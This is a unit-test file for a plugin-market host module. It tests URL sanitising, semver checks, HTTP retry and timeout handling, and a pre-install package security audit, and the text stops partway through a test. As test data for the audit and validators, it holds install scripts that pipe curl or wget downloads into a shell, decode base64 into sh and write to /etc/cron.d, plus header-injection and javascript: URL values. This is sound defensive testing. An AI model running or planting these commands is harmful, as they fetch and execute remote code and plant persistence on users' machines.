// Host 纯函数 / httpJson 单测（node:test）
//   node --test tools/test-host.mjs
//
// 测试策略：直接读取 ../lib/index.js 的真实源码，仅为隔离顶层 envUrl 对 process.env 的读取，
// 在模块前面注入固定的 process 绑定，并在末尾追加 export {...} 导出内部函数，
// 再通过 data: URL 以 ESM 加载。除这两处包装外，实现代码全部为真实源码，避免测副本造成漂移。
// lib/index.js 目前无相对 import；若将来新增 import，需改用 vm.SourceTextModule 或拆出纯模块。
import test from 'node:test'
import assert from 'node:assert/strict'
import { readFile } from 'node:fs/promises'
import fs from 'node:fs'
import { registerHooks } from 'node:module'
import { pathToFileURL } from 'node:url'

const SOURCE_URL = new URL('../lib/index.js', import.meta.url)
const SOURCE = await readFile(SOURCE_URL, 'utf8')

const EXPORTS = [
  'envUrl', 'makeUrl', 'abortableSleep', 'cancelError', 'retryAfterMs', 'SEMVER_RE',
  'validNpmName', 'licenseOf', 'safeUrl', 'normalizeRepoUrl', 'repoHostOf', 'httpJson',
  'isDshRelated', 'crossManifestSignals', 'auditPackage', 'stalenessOf', 'isNarrowNodeRange',
  'hasTrustedSource', 'sortSearchObjects', 'CATEGORY_RE', 'SORT_CRITERIA',
  'compactNpm', 'text', 'toNonNegInt', 'clampInt', 'pickNonNegInt',
  'pickCountStr', 'isTimeoutErr',
  'MAX_RETRY_AFTER_MS', 'MAX_JSON_BYTES', 'TOOL_TIMEOUT_MS',
  'searchTool', 'detailTool', 'installTool', 'githubTool',
]

// 加载真实 Host 源码；env 参数模拟模块加载时的 process.env（envUrl 在顶层执行一次）。
async function loadHost(env = {}) {
  const wrapped = [
    `const process = { env: ${JSON.stringify(env)} };`,
    SOURCE,
    `export { ${EXPORTS.join(', ')} };`,
  ].join('\n')
  const url = `data:text/javascript;base64,${Buffer.from(wrapped).toString('base64')}`
  return import(url)
}

const H = await loadHost()

// 直接 import DSH 运行时的 assertSupportedJsonSchema 校验工具 schema。
// 优先常规 Node 解析；若 DSH 以 Electron app.asar 打包，则按 DSH_INSTALL_DIR
// 派生 asar 路径并注册只读 ESM hook 加载真实 DSH 模块（不复制实现、不写死本机路径）。
async function loadDshSchemaAssert() {
  try {
    return await import('@deepseek-ai/dsh-tools')
  } catch (err) {
    const m = /^(.+\.asar)\/(.+)$/.exec((process.env.DSH_INSTALL_DIR || '').replace(/\\/g, '/'))
    if (!m) throw new Error(`无法直接 import DSH assertSupportedJsonSchema：${err.message}（请设置 DSH_INSTALL_DIR）`)
    const asarPath = m[1]
    const pkgRoot = m[2].replace(/\/node_modules\/@deepseek-ai\/dsh$/, '')
    const fd = fs.openSync(asarPath, 'r')
    const head = Buffer.alloc(16)
    fs.readSync(fd, head, 0, 16, 0)
    const hb = Buffer.alloc(head.readUInt32LE(12))
    fs.readSync(fd, hb, 0, hb.length, 16)
    const index = JSON.parse(hb.toString('utf8'))
    const dataBase = 8 + head.readUInt32LE(4)
    const read = (p) => {
      let node = index
      for (const k of p.split('/').filter(Boolean)) node = node?.files?.[k]
      if (!node || node.offset === undefined) return null
      const buf = Buffer.alloc(node.size)
      fs.readSync(fd, buf, 0, node.size, dataBase + Number(node.offset))
      return buf.toString('utf8')
    }
    const asarUrl = (p) => pathToFileURL(`${asarPath}/${p}`).href
    const relOf = (u) => {
      const s = String(u).replace(/\\/g, '/')
      const i = s.indexOf('.asar/')
      return i < 0 ? null : decodeURIComponent(s.slice(i + 6)).replace(/^\/+/, '')
    }
    const orig = { read: fs.readFileSync, exists: fs.existsSync, stat: fs.statSync }
    // DSH 运行时的 createRequire(import.meta.url) 需要只读 fs 支持
    fs.readFileSync = function (p, ...rest) {
      const r = relOf(p)
      if (r !== null) {
        const c = read(r)
        if (c !== null) return (rest[0] === 'utf8' || rest[0]?.encoding === 'utf8') ? c : Buffer.from(c, 'utf8')
      }
      return orig.read.call(this, p, ...rest)
    }
    fs.existsSync = function (p) {
      const r = relOf(p)
      return r !== null ? read(r) !== null : orig.exists.call(this, p)
    }
    fs.statSync = function (p, ...rest) {
      const r = relOf(p)
      if (r !== null) {
        const c = read(r)
        if (c !== null) return { isFile: () => true, isDirectory: () => false, size: Buffer.byteLength(c), mode: 0o100644, mtimeMs: 0 }
      }
      return orig.stat.call(this, p, ...rest)
    }
    const entryOf = (p) => {
      const pkg = read(`${p}/package.json`)
      if (!pkg) return 'index.js'
      const j = JSON.parse(pkg)
      let e = j.exports?.['.']?.import || j.exports?.['.']?.default || j.module || j.main || 'index.js'
      if (typeof e !== 'string') e = j.main || 'index.js'
      return e.replace(/^\.\//, '')
    }
    registerHooks({
      resolve(specifier, context, nextResolve) {
        if (specifier.startsWith('node:')) return nextResolve(specifier, context)
        const parent = context.parentURL || ''
        if (relOf(parent) !== null) {
          if (specifier.startsWith('.') || specifier.startsWith('/')) {
            return { url: new URL(specifier, parent).href, shortCircuit: true }
          }
          const p = `${pkgRoot}/node_modules/${specifier}`
          return { url: asarUrl(`${p}/${entryOf(p)}`), shortCircuit: true }
        }
        if (specifier === '@deepseek-ai/dsh-tools') {
          return { url: asarUrl(`${pkgRoot}/node_modules/@deepseek-ai/dsh-tools/lib/index.js`), shortCircuit: true }
        }
        return nextResolve(specifier, context)
      },
      load(url, context, nextLoad) {
        const p = relOf(url)
        if (p !== null) {
          const src = read(p)
          if (src === null) throw new Error(`DSH asar 中找不到模块：${p}`)
          const cjs = /\bmodule\.exports\b|\bexports\./.test(src) && !/^\s*export\s/m.test(src)
          if (cjs) {
            return { format: 'module', source: `const module={exports:{}};const exports=module.exports;const require=(s)=>{throw new Error('CJS require unsupported: '+s)};\n${src}\nexport default module.exports;\n`, shortCircuit: true }
          }
          return { format: 'module', source: src, shortCircuit: true }
        }
        return nextLoad(url, context)
      },
    })
    try {
      return await import('@deepseek-ai/dsh-tools')
    } finally {
      fs.readFileSync = orig.read
      fs.existsSync = orig.exists
      fs.statSync = orig.stat
    }
  }
}
const DSH_TOOLS = await loadDshSchemaAssert()
const assertSupportedJsonSchema = DSH_TOOLS.assertSupportedJsonSchema
if (typeof assertSupportedJsonSchema !== 'function') throw new Error('DSH assertSupportedJsonSchema 不可用')

function jsonResponse(data, status = 200, headers = {}) {
  return new Response(JSON.stringify(data), {
    status,
    headers: { 'content-type': 'application/json', ...headers },
  })
}

function withFetch(impl, fn) {
  const original = globalThis.fetch
  // 模拟真实 fetch：传入已 abort 的 signal 时立即以 AbortError 拒绝。
  globalThis.fetch = async (url, init = {}) => {
    if (init.signal?.aborted) {
      const e = new Error('The operation was aborted')
      e.name = 'AbortError'
      throw e
    }
    return impl(url, init)
  }
  return Promise.resolve().then(fn).finally(() => {
    globalThis.fetch = original
  })
}

// 缩短 httpJson 内部 AbortSignal.timeout(15000) 以便超时用例快速跑完，
// 其余逻辑（AbortSignal.any、TimeoutError 判定与退避）仍是真实实现。
function withFastTimeout(capMs, fn) {
  const original = AbortSignal.timeout
  AbortSignal.timeout = (ms) => original(Math.min(ms, capMs))
  // unref 的内部定时器可能让事件循环提前结算，使单测被 node:test 判为 cancelled；
  // 用 ref'd 保活定时器覆盖用例执行区间，finally 中清理。
  const keep = setTimeout(() => {}, 5000)
  return Promise.resolve().then(fn).finally(() => {
    clearTimeout(keep)
    AbortSignal.timeout = original
  })
}

function timeoutErrorFromSignal(signal) {
  const e = new Error('The operation was aborted due to timeout')
  e.name = signal?.reason?.name === 'AbortError' ? 'AbortError' : 'TimeoutError'
  return e
}

// ---------- envUrl ----------
test('envUrl: 读取受控 env，拒 http / 凭据 / 控制字符 / 非法 URL', async () => {
  const warnings = []
  const originalWarn = console.warn
  console.warn = (...args) => warnings.push(args.join(' '))
  try {
    const { envUrl } = await loadHost({
      OK: '  https://mirror.example.test/api///#frag  ',
      QUERY_SLASH: 'https://mirror.example.test/api/?token=abc/',
      HTTP: 'http://registry.example.test',
      USERINFO: 'https://user:pass@registry.example.test',
      CRLF: 'https://registry.example.test/\r\nX-Injected: 1',
      CTRL: 'https://registry.example.test/\u0000',
      BAD: 'not a url',
      EMPTY: '   ',
    })
    assert.equal(envUrl('OK', 'https://fallback.test'), 'https://mirror.example.test/api')
    assert.equal(envUrl('QUERY_SLASH', 'https://fallback.test'), 'https://mirror.example.test/api?token=abc/')
    for (const key of ['HTTP', 'USERINFO', 'CRLF', 'CTRL', 'BAD', 'EMPTY']) {
      assert.equal(envUrl(key, 'https://fallback.test'), 'https://fallback.test', key)
    }
    assert.equal(envUrl('MISSING', 'https://fallback.test'), 'https://fallback.test')
    assert.equal(warnings.length, 6, '每个非法 env 都应告警说明将回退默认公网端点')
    assert.ok(warnings.every(w => w.includes('[dsh-my-market] invalid endpoint env') && w.includes('回退默认')))
  } finally {
    console.warn = originalWarn
  }
})

test('顶层 envUrl 在模块加载时读取环境，影响工具实际请求 URL', async () => {
  const { searchTool } = await loadHost({
    DSH_MY_MARKET_SEARCH_API: 'https://mirror.example.test/api/?token=abc#frag',
  })
  let requested = ''
  await withFetch(async (url) => {
    requested = String(url)
    return jsonResponse({ total: 0, objects: [] })
  }, () => searchTool.execute({ query: 'dsh' }, {}))
  assert.equal(requested, 'https://mirror.example.test/api?token=abc&text=dsh&size=100')
})

// ---------- makeUrl ----------
test('makeUrl: 保留 base query、覆盖同名参数、去 hash、处理尾斜杠与 path', () => {
  assert.equal(
    H.makeUrl('https://api.example.test/v1?token=t1#frag', '/search', { q: 'a b', size: 10 }),
    'https://api.example.test/v1/search?token=t1&q=a+b&size=10',
  )
  assert.equal(
    H.makeUrl('https://registry.npmjs.org/', '/@scope%2Fpkg/latest'),
    'https://registry.npmjs.org/@scope%2Fpkg/latest',
  )
  assert.equal(
    H.makeUrl('https://api.example.test/?a=1', '', { a: 2, b: 3 }),
    'https://api.example.test/?a=2&b=3',
  )
})

// ---------- SEMVER_RE ----------
test('SEMVER_RE: 合法 semver（含 prerelease 与 build 元数据）', () => {
  for (const v of ['0.0.0', '1.0.0', '1.0.0-alpha.1+build.123', '10.20.30-rc.1+2026.12.23', '1.2.3+build-1']) {
    assert.equal(H.SEMVER_RE.test(v), true, v)
  }
})

test('SEMVER_RE: 拒绝前导零、空 prerelease 段、非法形式', () => {
  for (const v of ['01.0.0', '1.0.0-alpha..1', '1.0', 'v1.0.0', '1.0.0+', '1.0.0-', '1.2.3.4', '']) {
    assert.equal(H.SEMVER_RE.test(v), false, v)
  }
})

// ---------- validNpmName ----------
test('validNpmName: 普通名与 scoped 合法名', () => {
  for (const n of ['dsh-plugin', 'a', '@scope/pkg', '@my-scope/dsh-tool_1.2']) {
    assert.equal(H.validNpmName(n), true, n)
  }
})

test('validNpmName: 尾点、尾横线、大写 scope、保留名、超长与空值非法', () => {
  for (const n of ['dsh.', 'dsh-', '@scope/pkg.', '@Scope/pkg', 'node_modules', 'favicon.ico', 'A', 'a'.repeat(215), '']) {
    assert.equal(H.validNpmName(n), false, n)
  }
})

// ---------- abortableSleep ----------
test('abortableSleep: 正常等待后 resolve', async () => {
  const t0 = Date.now()
  await H.abortableSleep(30)
  assert.ok(Date.now() - t0 >= 20)
})

test('abortableSleep: 已 abort 的信号立即 reject AbortError', async () => {
  const ac = new AbortController()
  const deadline = new Error('TOOL_TIMEOUT: Host deadline exceeded')
  deadline.name = 'TimeoutReason'
  ac.abort(deadline)
  await assert.rejects(() => H.abortableSleep(5000, ac.signal), (e) => {
    assert.equal(e.name, 'AbortError')
    assert.equal(e.message, 'TOOL_TIMEOUT: Host deadline exceeded')
    assert.equal(e.cause, deadline)
    return true
  })
})

test('abortableSleep: 等待中 abort 立即 reject 并清理定时器', async () => {
  const ac = new AbortController()
  const t0 = Date.now()
  const pending = H.abortableSleep(5000, ac.signal)
  setTimeout(() => ac.abort(), 10)
  await assert.rejects(() => pending, { name: 'AbortError' })
  assert.ok(Date.now() - t0 < 500, 'abort 应立即结束等待，不应等满 5s')
})

// ---------- retryAfterMs / safeUrl / licenseOf ----------
test('retryAfterMs: 秒数、HTTP-date、上限与非法值（null 表示无/非法头，0 表示显式 0）', () => {
  const headers = (v) => ({ get: (k) => k === 'retry-after' ? v : null })
  assert.equal(H.retryAfterMs({ headers: headers('2') }), 2000)
  assert.equal(H.retryAfterMs({ headers: headers('9999') }), H.MAX_RETRY_AFTER_MS)
  assert.equal(H.MAX_RETRY_AFTER_MS, 10000)
  assert.equal(H.retryAfterMs({ headers: headers('0') }), 0)
  assert.equal(H.retryAfterMs({ headers: headers('-5') }), 0)
  assert.equal(H.retryAfterMs({ headers: headers('Wed, 01 Jan 2020 00:00:00 GMT') }), 0)
  const future = new Date(Date.now() + 3600_000).toUTCString()
  assert.equal(H.retryAfterMs({ headers: headers(future) }), H.MAX_RETRY_AFTER_MS)
  assert.equal(H.retryAfterMs({ headers: headers('nonsense') }), null)
  assert.equal(H.retryAfterMs({}), null)
})

test('safeUrl: 仅放行无凭据的 http(s) 且拒绝控制字符/超长', () => {
  assert.equal(H.safeUrl('https://example.test/a?b=1'), 'https://example.test/a?b=1')
  assert.equal(H.safeUrl('http://example.test'), 'http://example.test')
  for (const bad of ['javascript:alert(1)', 'https://u:p@example.test', 'https://a.test/\r\nX: 1', 'x'.repeat(2049), '', null]) {
    assert.equal(H.safeUrl(bad), '', String(bad))
  }
  // npm 仓库归一化：git+ / git:// 转成 https，仍拒绝 git+ssh 等不安全协议
  assert.equal(H.normalizeRepoUrl('git+https://github.com/a/b.git'), 'https://github.com/a/b.git')
  assert.equal(H.normalizeRepoUrl('git://github.com/a/b'), 'https://github.com/a/b')
  for (const bad of ['git+ssh://git@github.com/a/b.git', 'git+https://u:p@example.test/a', 'javascript:alert(1)', null]) {
    assert.equal(H.normalizeRepoUrl(bad), '', String(bad))
  }
  assert.equal(
    H.compactNpm({ package: { name: 'dsh-a', links: { repository: 'git+https://github.com/a/b' } } }).repository,
    'https://github.com/a/b',
  )
})

test('licenseOf: 字符串与 SPDX 对象', () => {
  assert.equal(H.licenseOf('MIT'), 'MIT')
  assert.equal(H.licenseOf({ type: 'Apache-2.0', url: 'https://example.test' }), 'Apache-2.0')
  assert.equal(H.licenseOf({}), '')
  assert.equal(H.licenseOf(null), '')
})

// ---------- httpJson（stub fetch）----------
test('httpJson: 429 + Retry-After: 0 零退避立即重试成功，携带正确 headers 与 signal', async () => {
  const t0 = Date.now()
  const calls = []
  await withFetch(async (url, init) => {
    calls.push({ url, init })
    if (calls.length < 3) return jsonResponse({ message: 'slow down' }, 429, { 'retry-after': '0' })
    return jsonResponse({ ok: true, objects: [] })
  }, async () => {
    const data = await H.httpJson('https://api.example.test/search')
    assert.deepEqual(data, { ok: true, objects: [] })
  })
  assert.equal(calls.length, 3)
  assert.ok(Date.now() - t0 < 400, '显式 Retry-After: 0 不应退避 500ms')
  assert.equal(calls[0].init.headers.accept, 'application/json')
  assert.equal(calls[0].init.headers['user-agent'], 'dsh-my-market')
  assert.ok(calls[0].init.signal instanceof AbortSignal)
})

test('httpJson: 429 无 Retry-After 时按 500ms/1000ms 指数退避', async () => {
  const t0 = Date.now()
  let calls = 0
  await withFetch(async () => {
    calls++
    return calls < 3 ? jsonResponse({}, 429) : jsonResponse({ ok: true })
  }, async () => {
    assert.deepEqual(await H.httpJson('https://api.example.test/search'), { ok: true })
  })
  assert.equal(calls, 3)
  assert.ok(Date.now() - t0 >= 1400, '应经历 500ms + 1000ms 退避')
})

test('httpJson: 持续 429 用尽 3 次后抛限流错误', async () => {
  let calls = 0
  await withFetch(async () => {
    calls++
    return jsonResponse({ msg: 'rate limited' }, 429, { 'retry-after': '0' })
  }, async () => {
    await assert.rejects(() => H.httpJson('https://api.example.test/search'), /HTTP 429.*触发限流.*rate limited/)
  })
  assert.equal(calls, 3)
})

test('httpJson: 5xx 可重试，404 不重试', async () => {
  let calls = 0
  await withFetch(async () => {
    calls++
    return calls === 1 ? jsonResponse({ err: 'boom' }, 502, { 'retry-after': '0' }) : jsonResponse({ ok: true })
  }, async () => {
    assert.deepEqual(await H.httpJson('https://api.example.test/s'), { ok: true })
  })
  assert.equal(calls, 2)

  calls = 0
  await withFetch(async () => {
    calls++
    return jsonResponse({ err: 'missing' }, 404)
  }, async () => {
    await assert.rejects(() => H.httpJson('https://api.example.test/s'), /HTTP 404.*missing/)
  })
  assert.equal(calls, 1)
})

test('httpJson: 请求超时触发退避重试，最终仍超时时抛超时错误', async () => {
  let calls = 0
  await withFastTimeout(25, () => withFetch(async (_url, init) => {
    calls++
    return new Promise((_resolve, reject) => {
      init.signal.addEventListener('abort', () => reject(timeoutErrorFromSignal(init.signal)))
    })
  }, async () => {
    await assert.rejects(() => H.httpJson('https://api.example.test/slow'), /请求超时（15s）/)
  }))
  assert.equal(calls, 3)
})

test('httpJson: 输入 signal 已取消时不发请求，立即 AbortError', async () => {
  const ac = new AbortController()
  ac.abort()
  let calls = 0
  await withFetch(async () => { calls++; return jsonResponse({}) }, async () => {
    await assert.rejects(() => H.httpJson('https://api.example.test/s', ac.signal), { name: 'AbortError' })
  })
  assert.equal(calls, 0)
})

test('httpJson: 429 退避期间取消，立即 AbortError 且不发起第 3 次请求', async () => {
  const ac = new AbortController()
  let calls = 0
  await withFetch(async () => {
    calls++
    if (calls === 2) ac.abort() // 在退避前取消，abortableSleep 应立即拒绝
    return jsonResponse({}, 429, { 'retry-after': '0' })
  }, async () => {
    await assert.rejects(() => H.httpJson('https://api.example.test/s', ac.signal), { name: 'AbortError' })
  })
  assert.equal(calls, 2)
})

test('httpJson: 等待 fetch 期间取消，立即 AbortError 且不重试', async () => {
  const ac = new AbortController()
  let calls = 0
  await withFetch(async (_url, init) => {
    calls++
    return new Promise((_resolve, reject) => {
      init.signal.addEventListener('abort', () => {
        if (ac.aborted) {
          const e = new Error('aborted')
          e.name = 'AbortError'
          reject(e)
        } else reject(timeoutErrorFromSignal(init.signal))
      })
    })
  }, async () => {
    setTimeout(() => ac.abort(), 10)
    await assert.rejects(() => H.httpJson('https://api.example.test/s', ac.signal), { name: 'AbortError' })
  })
  assert.equal(calls, 1)
})

test('httpJson: 响应体超限 / 非法 JSON / 非对象 JSON', async () => {
  let cancelled = false
  const bigBody = {
    getReader: () => ({
      read: async () => ({ done: false, value: new Uint8Array(H.MAX_JSON_BYTES + 1) }),
      cancel: async () => { cancelled = true },
      releaseLock: () => {},
    }),
  }
  await withFetch(async () => ({ ok: true, status: 200, headers: new Headers(), body: bigBody }), async () => {
    await assert.rejects(() => H.httpJson('https://api.example.test/big'), /上游响应体过大/)
  })
  assert.equal(cancelled, true, '超限应主动 cancel reader')

  const brokenBody = {
    getReader: () => ({
      read: async () => { throw new Error('stream broke') },
      releaseLock: () => {},
    }),
  }
  await withFetch(async () => ({ ok: true, status: 200, headers: new Headers(), body: brokenBody }), async () => {
    await assert.rejects(() => H.httpJson('https://api.example.test/stream'), /上游读取响应失败：stream broke/)
  })

  await withFetch(async () => new Response('{broken', { status: 200 }), async () => {
    await assert.rejects(() => H.httpJson('https://api.example.test/bad'), /上游返回非法 JSON/)
  })
  await withFetch(async () => jsonResponse([1, 2, 3]), async () => {
    await assert.rejects(() => H.httpJson('https://api.example.test/arr'), /上游返回数据格式异常/)
  })
})

test('isTimeoutErr: 识别 TimeoutError 及 reason/cause 形态，不吞掉外部取消', () => {
  const direct = new Error('timeout'); direct.name = 'TimeoutError'
  const byReason = new Error('aborted'); byReason.name = 'AbortError'; byReason.reason = direct
  const byCause = new Error('aborted'); byCause.name = 'AbortError'; byCause.cause = direct
  for (const e of [direct, byReason, byCause]) assert.equal(H.isTimeoutErr(e), true)
  const cancel = new Error('aborted'); cancel.name = 'AbortError'
  assert.equal(H.isTimeoutErr(cancel), false)
  assert.equal(H.isTimeoutErr(new Error('上游响应体过大')), false)
})

test('httpJson: 响应体读取阶段 TimeoutError / AbortError+TimeoutError reason 触发退避重试', async () => {
  const timeoutErr = () => {
    const e = new Error('The operation was aborted due to timeout')
    e.name = 'TimeoutError'
    return e
  }
  const abortWithTimeoutReason = () => {
    const e = new Error('The operation was aborted')
    e.name = 'AbortError'
    e.reason = timeoutErr()
    return e
  }
  // 成功响应体读取超时：第 1 次 TimeoutError，第 2 次成功（500ms 退避）。
  let calls = 0
  // outcomes 按请求尝试次数索引：Error 表示该次读体抛错，'empty' 表示空流，其余返回 payload。
  const bodyOf = (outcomes, payload = '{"ok":true}') => {
    let attempt = 0
    return {
      getReader: () => {
        const idx = attempt++
        let reads = 0
        return {
          read: async () => {
            const o = outcomes[idx]
            if (o instanceof Error) throw o
            if (o === 'empty' || reads++ > 0) return { done: true }
            return { done: false, value: new TextEncoder().encode(payload) }
          },
          cancel: async () => {},
          releaseLock: () => {},
        }
      },
    }
  }
  const bodyRetry = bodyOf([timeoutErr()])
  await withFetch(async () => {
    calls++
    return { ok: true, status: 200, headers: new Headers(), body: bodyRetry }
  }, async () => {
    assert.deepEqual(await H.httpJson('https://api.example.test/body-timeout'), { ok: true })
  })
  assert.equal(calls, 2, '读体 TimeoutError 应退避重试 1 次')

  // 内部 abort 以 AbortError + reason=TimeoutError 形态出现时，不得误报「请求已取消」；
  // 用尽 3 次后应报请求超时。
  calls = 0
  const bodyTimeoutAll = bodyOf([abortWithTimeoutReason(), abortWithTimeoutReason(), abortWithTimeoutReason()], '')
  await withFetch(async () => {
    calls++
    return { ok: true, status: 200, headers: new Headers(), body: bodyTimeoutAll }
  }, async () => {
    await assert.rejects(() => H.httpJson('https://api.example.test/body-abort'), /请求超时（15s），上游无响应/)
  })
  assert.equal(calls, 3)

  // 非 ok 响应读错误体超时：同样转「请求超时」并退避重试（502 可重试）。
  calls = 0
  await withFetch(async () => {
    calls++
    if (calls === 1) return { ok: false, status: 502, headers: new Headers(), body: bodyOf([timeoutErr()], '') }
    return jsonResponse({ ok: true })
  }, async () => {
    assert.deepEqual(await H.httpJson('https://api.example.test/error-body-timeout'), { ok: true })
  })
  assert.equal(calls, 2, '非 ok 响应读错误体超时也应退避重试')

  // 读体期间外部取消优先于 TimeoutError，立即 AbortError 且不重试。
  const ac = new AbortController()
  calls = 0
  await withFetch(async () => {
    calls++
    ac.abort()
    return { ok: true, status: 200, headers: new Headers(), body: bodyOf([timeoutErr()], '') }
  }, async () => {
    await assert.rejects(() => H.httpJson('https://api.example.test/body-cancel', ac.signal), { name: 'AbortError' })
  })
  assert.equal(calls, 1, '外部取消不应触发重试')
})

// ---------- 工具契约与 apply ----------
// DSH Host 契约：ToolDefinition.timeoutMs 由宿主读取并转换为 exec.signal 的总超时预算，
// 需覆盖 httpJson 3 次 × 15s fetch + 默认退避（500ms + 1000ms）。
test('4 个 ToolDefinition 均显式声明 timeoutMs，与 httpJson 内部预算对齐', () => {
  assert.ok(H.TOOL_TIMEOUT_MS >= 3 * 15000 + 1500, '宿主超时需覆盖 3 次 fetch 与默认退避')
  for (const tool of [H.searchTool, H.detailTool, H.installTool, H.githubTool]) {
    assert.equal(tool.timeoutMs, H.TOOL_TIMEOUT_MS, tool.name)
    assert.equal(typeof tool.execute, 'function', tool.name)
    assert.equal(typeof tool.output.render, 'function', tool.name)
  }
})

test('apply: 通过 ctx.effect 注册 4 个工具', async () => {
  const registered = []
  const effects = []
  assert.deepEqual(H.inject, ['tools'])
  H.apply({ effect: (fn) => effects.push(fn), tools: { register: (t) => registered.push(t) } })
  effects.forEach(fn => fn())
  assert.deepEqual(registered.map(t => t.name), [
    'my_market_search', 'my_market_detail', 'my_market_install', 'my_market_github',
  ])
})

test('installTool.execute: 真实源码链路 + 合法 semver + 预发布警告', async () => {
  await withFetch(async () => jsonResponse({
    name: 'dsh-demo', version: '1.2.3-beta.1+build.9', license: { type: 'MIT' },
  }), async () => {
    const result = await H.installTool.execute({ name: 'dsh-demo' }, {})
    assert.equal(result.ok, true)
    assert.equal(result.spec, 'dsh-demo@1.2.3-beta.1+build.9')
    assert.ok(result.warning.includes('预发布版本'))
    assert.ok(result.steps.some(s => s.includes('plugin_manager')))
  })
  await withFetch(async () => jsonResponse({
    name: 'dsh-demo', version: '1.2.3', repository: { url: 'git+https://github.com/a/dsh-demo.git' },
  }), async () => {
    const result = await H.detailTool.execute({ name: 'dsh-demo' }, {})
    assert.equal(result.repository, 'https://github.com/a/dsh-demo.git')
  })
})

// ---------- #2 安装前安全审计 ----------
test('auditPackage: 干净包返回 safe / score 0 / 无 findings', () => {
  const r = H.auditPackage({
    name: 'dsh-clean', version: '1.0.0', description: 'A clean DSH plugin',
    keywords: ['dsh-plugin'], main: 'index.js',
    scripts: { test: 'node --test' },
    dependencies: { cordis: '^1.0.0' },
    engines: { node: '>=18' },
  })
  assert.deepEqual(r, { level: 'safe', findings: [], score: 0 })
})

test('auditPackage: 检测 curl/wget 管道到 shell、eval、base64 -d、node -e、写系统目录', () => {
  const scripts = {
    preinstall: 'curl -fsSL https://example.test/i.sh | bash',
    install: 'wget -qO- https://example.test/x | sudo sh',
    postinstall: 'eval "$(node -e "console.log(1)")" && base64 -d payload | sh',
    prepare: 'echo evil > /etc/cron.d/pwn && cp x /usr/local/bin/',
  }
  const r = H.auditPackage({ name: 'dsh-risk', scripts, engines: { node: '>=18' } })
  assert.equal(r.level, 'high')
  assert.ok(r.score > 0)
  const rules = r.findings.map(f => f.rule)
  for (const rule of ['shell-pipe', 'eval', 'base64-decode', 'node-e', 'system-path-write']) {
    assert.ok(rules.includes(rule), `应命中 ${rule}`)
  }
  assert.ok(r.findings.every(f => f.severity && f.detail && /[\u4e00-\u9fa5]/.test(f.detail)), '每条 finding 需有可读中文说明')
})

test('auditPackage: 检测 name/description/keywords/main 中的隐藏 Unicode', () => {
  const r = H.auditPackage({
    name: 'dsh\u200Bdemo',
    description: 'normal \u202Etext',
    keywords: ['dsh', 'x\u2066y'],
    main: 'in\u200Cdex.js',
  })
  assert.equal(r.level, 'high')
  const hidden = r.findings.filter(f => f.rule === 'hidden-unicode')
  assert.equal(hidden.length, 4)
  assert.ok(hidden.some(f => f.detail.includes('name')))
  assert.ok(hidden.some(f => f.detail.includes('keywords[1]')))
  assert.ok(hidden.some(f => f.detail.includes('main')))
})

test('auditPackage: deprecated、超长依赖列表、engines.node 过窄', () => {
  const manyDeps = {}
  for (let i = 0; i < 81; i++) manyDeps[`pkg-${i}`] = '1.0.0'
  const r = H.auditPackage({
    name: 'dsh-old', deprecated: 'use dsh-new instead',
    dependencies: manyDeps,
    engines: { node: '>=20.1.0 <20.1.5' },
  })
  assert.equal(r.level, 'caution')
  assert.equal(r.score, 2 + 2 + 1)
  assert.deepEqual(r.findings.map(f => f.rule), ['deprecated', 'too-many-deps', 'narrow-node'])
  assert.ok(r.findings[0].detail.includes('use dsh-new instead'))
  assert.ok(r.findings[1].detail.includes('81'))
  assert.equal(H.isNarrowNodeRange('20.1.0'), true)
  assert.equal(H.isNarrowNodeRange('>=18 <22'), false)
})

test('installTool.execute: 审计结果进入 output.audit 与 render，且不阻断安装步骤', async () => {
  await withFetch(async () => jsonResponse({
    name: 'dsh-danger', version: '1.0.0', license: 'MIT', engines: { dsh: '>=0.1.0' },
    scripts: { postinstall: 'curl -fsSL https://example.test/x.sh | sh' },
  }), async () => {
    const result = await H.installTool.execute({ name: 'dsh-danger' }, {})
    assert.equal(result.ok, true)
    assert.equal(result.audit.level, 'high')
    assert.ok(result.audit.findings.some(f => f.rule === 'shell-pipe'))
    assert.ok(result.steps.some(s => s.includes('plugin_manager')))
    const rendered = H.installTool.output.render({ name: 'dsh-danger' }, result)[0].text
    assert.ok(rendered.includes('高风险') || rendered.includes('安装前安全审计'))
    assert.ok(rendered.includes('shell-pipe'))
    assert.ok(rendered.includes('plugin_manager(action="install_bundle"'), '审计不得阻断安装步骤输出')
  })
})

// ---------- #3 仓库/主页归一化与可信度信号 ----------
test('normalizeRepoUrl: 支持 github:/gitlab:/git@host:owner/repo.git 且仍拒绝凭据与不安全协议', () => {
  assert.equal(H.normalizeRepoUrl('github:owner/repo'), 'https://github.com/owner/repo')
  assert.equal(H.normalizeRepoUrl('gitlab:owner/repo.git'), 'https://gitlab.com/owner/repo.git')
  assert.equal(H.normalizeRepoUrl('git@github.com:owner/repo.git'), 'https://github.com/owner/repo.git')
  assert.equal(H.normalizeRepoUrl('git@gitlab.com:group/repo'), 'https://gitlab.com/group/repo')
  assert.equal(H.repoHostOf('https://github.com/a/b'), 'github.com')
  assert.equal(H.repoHostOf('https://gitee.com/a/b'), 'gitee.com')
  for (const bad of [
    'github:u:p@owner/repo', 'github:owner/repo\r\nX: 1',
    'git@github.com:owner/repo?x=1', 'git+ssh://git@github.com/owner/repo.git',
    'javascript:alert(1)',
  ]) {
    assert.equal(H.normalizeRepoUrl(bad), '', bad)
  }
})

test('compactNpm / detailTool: homepage、repoHost、stars/forks/pushedAt 缺失时为空字符串，存在时如实输出', () => {
  const compact = H.compactNpm({
    package: {
      name: 'dsh-a', version: '1.0.0', date: new Date(Date.now() - 400 * 86400000).toISOString(),
      homepage: 'https://example.test/home',
      links: { repository: 'github:owner/repo' },
    },
  })
  assert.equal(compact.homepage, 'https://example.test/home')
  assert.equal(compact.repository, 'https://github.com/owner/repo')
  assert.equal(compact.repoHost, 'github.com')
  assert.equal(compact.stars, '')
  assert.equal(compact.forks, '')
  assert.equal(compact.pushedAt, '')
  assert.equal(compact.lifecycle, 'stale')

  const withSignals = H.compactNpm({
    stars: 42, forks: 7, pushedAt: new Date().toISOString(),
    package: { name: 'dsh-b', links: { repository: 'git@gitee.com:org/repo.git' } },
  })
  assert.equal(withSignals.stars, '42')
  assert.equal(withSignals.forks, '7')
  assert.equal(withSignals.repoHost, 'gitee.com')
  assert.equal(withSignals.lifecycle, 'active')

  return withFetch(async () => jsonResponse({
    name: 'dsh-b', version: '1.0.0', homepage: 'https://example.test',
    repository: 'github:owner/repo',
    'dist-tags': { latest: '1.0.0', next: '2.0.0-beta.1' },
